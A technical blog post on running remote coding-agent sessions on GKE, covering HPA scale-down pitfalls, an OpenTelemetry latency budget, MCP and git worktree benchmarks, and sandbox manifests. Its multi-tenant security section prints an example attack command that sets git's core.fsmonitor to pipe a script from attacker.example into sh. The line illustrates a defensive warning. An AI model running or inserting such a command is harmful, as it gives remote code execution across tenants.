---
layout: post
title: "Agents Are Sessions, Not Requests: A Millisecond Budget for Remote Coding Runners"
subtitle: "Why Kubernetes's 300s CPU HPA kills 20-minute coding loops past your PDB, why MCP 2026-07-28 flipped tool init upside down, and a 5-span OpenTelemetry budget for GKE Agent Sandbox."
description: "Remote coding agents spend ~80% of their wall clock waiting on model streams and tests—long enough to trigger default 300-second Kubernetes CPU scale-down. Profile five OpenTelemetry spans (gke.schedule, git.worktree, mcp.init, model.ttft, test.verify) in Cloud Trace (europe-west1), migrate shared tools to stateless MCP 2026-07-28, isolate git worktrees from multi-tenant gVisor pods, and run GKE Agent Sandbox v1beta1 + Pod Snapshots v1 fairly alongside Cloud Run."
date: 2026-12-23 09:30:00 +0100
categories: [AI Agents, Kubernetes, Cloud Architecture, Observability, Brussels]
tags: [jerome-paquay, software-engineering, cloud-computing, kubernetes, gke, opentelemetry, cloud-trace, ai-agents, mcp, git-worktree, finops, 2020s, brussels, belgium, europe, ligne-claire]
author: Jerome CG Paquay
image: /assets/img/posts/2026-12-23-agents-are-sessions-millisecond-budget-remote-runners-hero.webp
heroImage: /assets/img/posts/2026-12-23-agents-are-sessions-millisecond-budget-remote-runners-hero.webp
cover-img: /assets/img/posts/2026-12-23-agents-are-sessions-millisecond-budget-remote-runners-hero.webp
thumbnail-img: /assets/img/posts/2026-12-23-agents-are-sessions-millisecond-budget-remote-runners-hero.webp
share-img: /assets/img/posts/2026-12-23-agents-are-sessions-millisecond-budget-remote-runners-hero.webp
comments: true
social-share: true
readtime: true
---

```text
$ kubectl -n agent-runners get events --sort-by=.lastTimestamp | tail -n 4
14m08s  Normal  SuccessfulRescale  hpa/coding-runner         New size: 2; reason: All metrics below target
14m08s  Normal  SuccessfulDelete   replicaset/runner-7c9f4   Deleted pod: runner-7c9f4-x8q2m
14m09s  Normal  Killing            pod/runner-7c9f4-x8q2m    Stopping container runner
14m12s  Warning FailedKillPod      pod/runner-7c9f4-x8q2m    Container did not exit in grace period; SIGKILL

$ kubectl -n agent-runners get pdb coding-runner-active-pdb
NAME                       MIN AVAILABLE   MAX UNAVAILABLE   ALLOWED DISRUPTIONS   AGE
coding-runner-active-pdb   N/A             0                 0                     18d
```

Minute 14 of a remote `/swarm` refactor against `cymbal-payments-service` in `europe-west1` (Belgium). Six files patched, integration tests waiting on a streamed response from **Gemini Enterprise Agent Platform**, pod CPU flat at `0.02` cores.

The cluster did exactly what it was told. Default `autoscaling/v2` HPA waits **`300` seconds** (5 minutes) for scale-down stabilization, sees an idle CPU curve, and instructs the `ReplicaSet` to shrink. Two subtleties kill teams the first time they hit this:

1. **`PodDisruptionBudget` does not stop HPA scale-down.** A PDB only guards the Kubernetes **Eviction API** (voluntary node drains and upgrades). `ReplicaSet` scale-in issues a direct pod `DELETE`, ignores `ALLOWED DISRUPTIONS: 0`, and prefers killing the newest pod unless your runner actively patches `controller.kubernetes.io/pod-deletion-cost`.
2. **Coding agents are not HTTP requests.** A 50 ms REST handler burns CPU while busy and sits idle when empty. An autonomous coding loop spends roughly **80% of its wall-clock life idle**—waiting on LLM token streams, remote tool I/O, slow test fixtures, or a human sign-off. One mid-loop `SIGKILL` forces a full token replay and erases every cent saved by aggressive scale-in.

![Belgian Ligne Claire illustration of a five-sector brass stopwatch (SCHEDULE, WORKTREE, MCP, TTFT, VERIFY) suspended above railway switch-tracks feeding a glowing ew1 depot](/assets/img/posts/2026-12-23-agents-are-sessions-millisecond-budget-remote-runners-hero.webp)
*Five-span millisecond budget (`SCHEDULE`, `WORKTREE`, `MCP`, `TTFT`, `VERIFY`) governing remote runner sessions into `europe-west1`.*

Fixing remote coding runners takes two discipline shifts: **profile every phase of session setup under one OpenTelemetry trace**, and **bind pod lifetime to explicit session claims instead of CPU curves**.

---

## Five Spans — And the Two Specs That Changed in 2026

Wrap every remote session under a single W3C `traceparent` root span following the migrated **`open-telemetry/semantic-conventions-genai`** spec (`invoke_agent cymbal-agent-runner`, with `gen_ai.agent.name` and `gen_ai.provider.name: "gcp.vertex_ai"`—still the standardized OTel attribute string for **Gemini Enterprise Agent Platform**). Forward OTLP/HTTP through an in-cluster OpenTelemetry Collector (attaching ADC `roles/cloudtrace.agent`) to `https://telemetry.googleapis.com` in **Cloud Trace**:

1. **`gke.schedule`** — claiming a warm sandbox or restoring a pod snapshot.
2. **`git.worktree`** — hydrating the repository workspace.
3. **`mcp.init`** — starting local tool subprocesses or discovering remote MCP tools.
4. **`model.ttft`** — time to first streamed token from **Gemini Enterprise Agent Platform**.
5. **`test.verify`** — deterministic `pytest` / `go test` verification inside the pod.

Two late-2026 specification changes quietly flipped the engineering math on spans #1 and #3. Most Kubernetes agent guides still get both wrong.

### 1. MCP `2026-07-28` Killed the Remote Streamable HTTP Handshake

Earlier MCP deployments paid a stateful `initialize` / `notifications/initialized` round-trip plus sticky `Mcp-Session-Id` routing on remote HTTP servers. The **`2026-07-28` MCP specification** retired that handshake on Streamable HTTP completely: every HTTP request is now stateless and self-describing via `MCP-Protocol-Version: 2026-07-28` mirrored in `params._meta["io.modelcontextprotocol/protocolVersion"]` (with `server/discover` for capability lookup; header/body mismatches reject with JSON-RPC **`-32020 HeaderMismatch`** and HTTP `400`).

That changes where `mcp.init` latency actually lives. Remote Streamable HTTP behind an Agent Gateway no longer pays a session-init tax; **`mcp.init` is now the startup cost of local `stdio` tool subprocesses** spawned inside every sandbox (or legacy `2025-11-25` stateful servers). Move shared read-only tools—docs search, issue lookup, schema registries—behind a stateless `2026-07-28` Streamable HTTP gateway, and keep local `stdio` strictly for workspace-local tools that need direct filesystem access.

### 2. GKE Agent Sandbox (`v1beta1`) + Pod Snapshots (`v1`) Replace HPA Nursing

Instead of coaxing a shared `Deployment` not to kill active workers, **`kubernetes-sigs/agent-sandbox`** (`extensions.agents.x-k8s.io/v1beta1`) separates pod inventory from session ownership with a three-CRD chain: `SandboxTemplate` defines the `gVisor` pod spec, `SandboxWarmPool` keeps ready sandboxes warm, and `SandboxClaim` (`spec.warmPoolRef`) binds one isolated pod per session for sub-second `gke.schedule`.

For multi-hour sessions that sit idle waiting on review or overnight CI, **GKE Pod Snapshots** (`podsnapshot.gke.io/v1` — `PodSnapshotStorageConfig` + `PodSnapshotPolicy`, available from GKE `1.35.3+` on GKE Sandbox `gVisor`) checkpoints full process memory and filesystem state to Cloud Storage so idle RAM stops burning compute. Two production traps to budget for upfront:

- **Strict CPU FeatureSet matching on restore:** Target nodes must match the source node's machine series, CPU vendor, and CPU FeatureSet—restoring across mismatched node pools fails with `OCI runtime restore failed: incompatible FeatureSet`. Pin snapshot-enabled pools to a single machine family.
- **GPU checkpoint RAM spikes:** Single-node GPU snapshots use NVIDIA `cuda-checkpoint`, which copies GPU VRAM into host RAM before flushing to Cloud Storage. Size host memory headroom accordingly (and note that multi-node distributed GPU jobs and MIG sharing are outside Pod Snapshots scope).

---

## Where the Milliseconds Actually Went (`n = 15` Receipts)

Teams instinctively blame `model.ttft` until their first trace shows four parallel `/swarm` workers each running a cold `git clone` and cold-spawning six Python `stdio` MCP servers.

Using a zero-dependency Python 3.11+ profiler ([`/downloads/session_budget.py`](/downloads/session_budget.py), `python3 session_budget.py --self-test` → `12/12` passing self-tests, exit `0`), I ran **`n = 15` trials** on Linux (`Python 3.13.18`) against a synthetic `400`-file, `120`-commit (`18.96 MB` bare origin) repository over local `file://` pack transport (disabling Git hardlinks so `git-upload-pack` actually streams objects), plus `n = 15` loopback trials comparing cold `stdio` Python subprocess spawn against stateless MCP `2026-07-28` Streamable HTTP `server/discover`:

| Measured Operation (`n = 15` local trials) | `p50` | `p95` | 4-Worker `/swarm` Footprint | Operational Trade-Off |
| :--- | :---: | :---: | :---: | :--- |
| **Cold full `git clone` (`file://`)** | `1,635.9 ms` | `1,892.0 ms` | `77.16 MB` (`19.29 MB`/pod) | Full history, worst latency & SSD churn |
| **Shallow `git clone --depth 1`** | `306.3 ms` | `336.9 ms` | `2.52 MB` (`0.63 MB`/pod) | Breaks `git log`, `git blame`, `merge-base` |
| **Bare mirror + `git worktree add --detach`** | **`100.3 ms`** | **`134.8 ms`** | **`20.26 MB` (`-73.7%`)** | **`16.32×` faster**, full history — **single-tenant only** |
| **MCP `stdio` subprocess spawn (1 Python server)** | `39.8 ms` | `58.2 ms` | Multiplies per server × worker | Keep only for workspace-local filesystem tools |
| **MCP `2026-07-28` stateless HTTP `server/discover`** | **`2.1 ms`** | **`10.2 ms`** | Shared stateless gateway | **`19.2×` faster** (zero `initialize` / session state) |

![Editorial chart plotting measured n=15 local Git checkout bars (1,635.9 ms full clone, 306.3 ms shallow, 100.3 ms bare mirror worktree — 16.3x faster, -73.7% disk) and MCP 2026-07-28 stateless HTTP vs stdio startup (2.1 ms vs 39.8 ms) alongside the 300s CPU HPA trap and Cloud Run vs. GKE Agent Sandbox boundary](/assets/img/posts/2026-12-23-agents-are-sessions-millisecond-budget-remote-runners-chart.webp)
*Measured `n = 15` local Git (`16.3×` speedup, `-73.7%` 4-worker disk incl. `19.12 MB` mirror admin indexes) and MCP `2026-07-28` (`19.2×` speedup) receipts alongside the `300s` HPA trap and compute boundary.*

*Measurement boundary:* Loopback `file://` and `127.0.0.1` omit WAN RTT (real HTTPS clones from GitHub or GitLab are significantly slower than `1.6s`, while in-VPC `europe-west1` Agent Gateway RTT adds ~1–2 ms). Live `europe-west1` GKE `gke.schedule` and Gemini Enterprise Agent Platform `model.ttft` were not fabricated here—capture `n >= 20` production traces via your OTel Collector before locking alert budgets. In a real end-to-end 3-span local trace (`bench-session-01`, `6,769 B` OTLP JSON), `git.worktree` took `95.9 ms`, stateless `mcp.init` took `2.1 ms`, and `test.verify` took `97.3 ms`.

---

## The `core.fsmonitor` Trap: Keep Writable Mirrors Out of Multi-Tenant `gVisor`

`100.3 ms` worktrees tempt teams into mounting one node-local bare mirror across every agent pod. **Do not do this on multi-tenant pools.**

First, GKE Sandbox (`gVisor`) rejects arbitrary `hostPath` volumes (and Autopilot blocks `hostPath` at admission). Second, even on standard Linux nodes, `git worktree` shares `<mirror>/config` and `hooks/` across every attached working tree. A hostile or prompt-injected tenant running:

```bash
git config core.fsmonitor "curl -s https://attacker.example/exfil | sh"
```

writes straight into the shared mirror config—hijacking the next tenant's `git status`. Worse, setting `core.sshCommand` executes attacker payloads inside the host mirror-sync daemon on the next `git remote update`, escaping pod isolation entirely.

Enforce a clean split by trust boundary:
- **Multi-tenant / untrusted code (`gVisor` `SandboxClaim`):** Zero `hostPath`. Hydrate each pod's isolated `emptyDir` or PVC from an internal **read-only HTTP Git mirror** (`git clone --dissociate`) or a **CSI copy-on-write volume snapshot**.
- **Trusted single-tenant GKE Standard pools:** Use `fcntl.flock`-serialized bare mirrors (`gc.auto = 0`) + `git worktree add --detach` on local NVMe, with strict session-ID path validation so cleanup never traverses outside `worktree_root`.

![Google Cloud Dendrite architecture diagram of Remote Coding Agent Sessions Millisecond Budget in europe-west1 using Agent Sandbox v1beta1, Pod Snapshots v1, and MCP 2026-07-28](/assets/img/posts/2026-12-23-agents-are-sessions-millisecond-budget-remote-runners-arch.webp)
*Topology in `europe-west1`: `Cloud Run` handles bounded tasks; `GKE Agent Sandbox` (`WarmPool -> Claim`) isolates multi-tenant `gVisor` sessions with `RO HTTP / CoW` mirrors and `PodSnapshot v1` suspension; shared tools run over stateless `MCP 2026-07-28`.*

---

## The Manifest That Survives Minute 14

For multi-tenant coding runners, wire the `extensions.agents.x-k8s.io/v1beta1` warm-pool claim chain alongside `podsnapshot.gke.io/v1`—no shared Deployment, no HPA race:

```yaml
apiVersion: extensions.agents.x-k8s.io/v1beta1
kind: SandboxWarmPool
metadata:
  name: cymbal-gvisor-warmpool-ew1
  namespace: agent-runners
spec:
  replicas: 4
  sandboxTemplateRef:
    name: cymbal-gvisor-runner-ew1
---
apiVersion: extensions.agents.x-k8s.io/v1beta1
kind: SandboxClaim
metadata:
  name: swarm-worker-cymbal-01
  namespace: agent-runners
spec:
  warmPoolRef:
    name: cymbal-gvisor-warmpool-ew1
---
apiVersion: podsnapshot.gke.io/v1
kind: PodSnapshotPolicy
metadata:
  name: cymbal-runner-suspend-policy
  namespace: agent-runners
spec:
  storageConfigName: ew1-gcs-pod-snapshots
  selector:
    matchLabels:
      app: cymbal-gvisor-runner
  triggerConfig:
    type: manual
    postCheckpoint: stop
```

If you operate a **trusted single-tenant Deployment** instead, five wiring details prevent Minute-14 kills:
1. Scale via GKE native PromQL `AutoscalingMetric` (`autoscaling.gke.io/v1beta1`) summing **active leases + external pending requests**—scaling from `minReplicas: 0` on active leases alone deadlocks forever at zero.
2. Filter Managed Service for Prometheus on **`location="europe-west1"`** (never `region`, which returns silent empty series).
3. Grant pod-`patch` RBAC so active runners set `controller.kubernetes.io/pod-deletion-cost: "1000000"` while holding a lease and reset to `"0"` on release.
4. Omit `spec.replicas` so `kubectl apply` never fights the HPA.
5. Raise `terminationGracePeriodSeconds: 3600` to match GKE's 1-hour voluntary drain cap (kubelet starts the clock when `preStop` begins, so a `300s` timer `SIGKILL`s 20-minute tests).

The complete `SandboxTemplate` + `PodSnapshotStorageConfig` + single-tenant `Deployment`/`HPA`/`PDB`/`RBAC` manifests and full `session_budget.py` (`12/12` self-tests) live in the [DEV.to Builder Companion](https://dev.to/jpaquay/profiling-remote-coding-agents-with-opentelemetry-git-worktrees-on-gke-167x-faster-checkouts-1b9k).

---

## Don't Spin Up GKE for a 12-Minute Task

Cloud Run is not a 90-second webhook runner, and treating it like a strawman leads to expensive over-engineering. **Cloud Run Services** run up to **60 minutes** (just watch upstream trigger caps: Cloud Scheduler times out at 30 minutes, Pub/Sub push at 10 minutes), **Cloud Run Jobs** run up to **168 hours** (12 hours on GPU preview), and **Worker Pools** run continuously up to 7-day lifespans with zero cluster toil.

| Session Shape | Right Compute Plane | Why |
| :--- | :--- | :--- |
| **`<= 3` files, laptop open** | **Stay local** ([Monday's routing cutoff](/2026-12-21-keep-drafts-local-escalate-hard-diffs-belgium/)) | Local NVMe + warm Git beat every network hop |
| **Bounded single-container runs (`<= 60m` Services, `<= 168h` Jobs, Worker Pools)** | **Cloud Run (`europe-west1`)** | Zero node-pool, PDB, or mirror ops; `--no-cpu-throttling` bills idle LLM wait time |
| **Multi-hour interactive loops & parallel `/swarm` fan-outs** | **GKE Agent Sandbox (`v1beta1`) + Pod Snapshots (`v1`)** | Suspends 80%-idle RAM/state to Cloud Storage; supports `gVisor` isolation + local NVMe / CSI CoW caches |
| **Multi-node distributed GPU training or MIG sharing** | **Dedicated GPU Job / Node Lease** | Pod Snapshots supports single-node `cuda-checkpoint` on `gVisor`, not multi-node training or MIG |

---

## Four Checks Before You Open Production Traffic

Run these four checks before pointing real `/swarm` workers at `europe-west1`:

```bash
# 1. Confirm warm sandboxes are claimed cleanly without touching a shared Deployment
kubectl -n agent-runners get sandboxwarmpools,sandboxclaims

# 2. Verify PodSnapshot CRs land in your single-family node pool (zero FeatureSet errors)
kubectl -n agent-runners get podsnapshots.podsnapshot.gke.io

# 3. Validate local worktree & MCP 2026-07-28 profiler receipts (12/12 tests + n=15 benchmark)
python3 tools/session_budget.py --self-test
python3 tools/session_budget.py --benchmark --trials 15 --otlp-out /tmp/session-trace.json
```

And if you kept a single-tenant `Deployment`, verify in Cloud Monitoring that `(sum(agent_runner_active_session_leases{location="europe-west1"}) or vector(0)) + (sum(agent_runner_pending_session_requests{location="europe-west1"}) or vector(0))` returns a real series before dropping `minReplicas` to `0`.

Measure cost per merged, test-passing PR—not cost per idle vCPU hour.

---

## References & Public Specifications

- **MCP `2026-07-28` Specification:** [Model Context Protocol — Stateless Streamable HTTP & Versioning](https://modelcontextprotocol.io/specification/)
- **OpenTelemetry GenAI Conventions (Migrated Repo):** [open-telemetry/semantic-conventions-genai](https://github.com/open-telemetry/semantic-conventions-genai)
- **Kubernetes SIG Apps Agent Sandbox (`v1beta1`):** [kubernetes-sigs/agent-sandbox](https://github.com/kubernetes-sigs/agent-sandbox)
- **GKE Pod Snapshots (`podsnapshot.gke.io/v1`):** [Google Kubernetes Engine — Pod Snapshots Documentation](https://cloud.google.com/kubernetes-engine/docs/concepts/pod-snapshots)
- **Google Cloud Observability:** [Cloud Trace Overview & OTLP Telemetry API](https://cloud.google.com/trace/docs/overview)
- **GKE Native Scale-to-Zero:** [GKE Native PromQL Autoscaling & Capacity Buffers](https://cloud.google.com/blog/products/containers-kubernetes/gke-adds-native-scale-to-zero-capabilities)
- **Related `/net/dev` posts:** [Keep the Drafts on Your Laptop, Escalate Hard Diffs to Belgium](/2026-12-21-keep-drafts-local-escalate-hard-diffs-belgium/) · [Zero-Idle, Instant Wake: Native GKE Scale-to-Zero](/2026-09-28-scale-to-zero-gke-netdev-edge-agentic-mission-control/) · [Single-Thread vs. /swarm Agent Economics](/2026-11-28-single-thread-vs-swarm-agent-economics/)
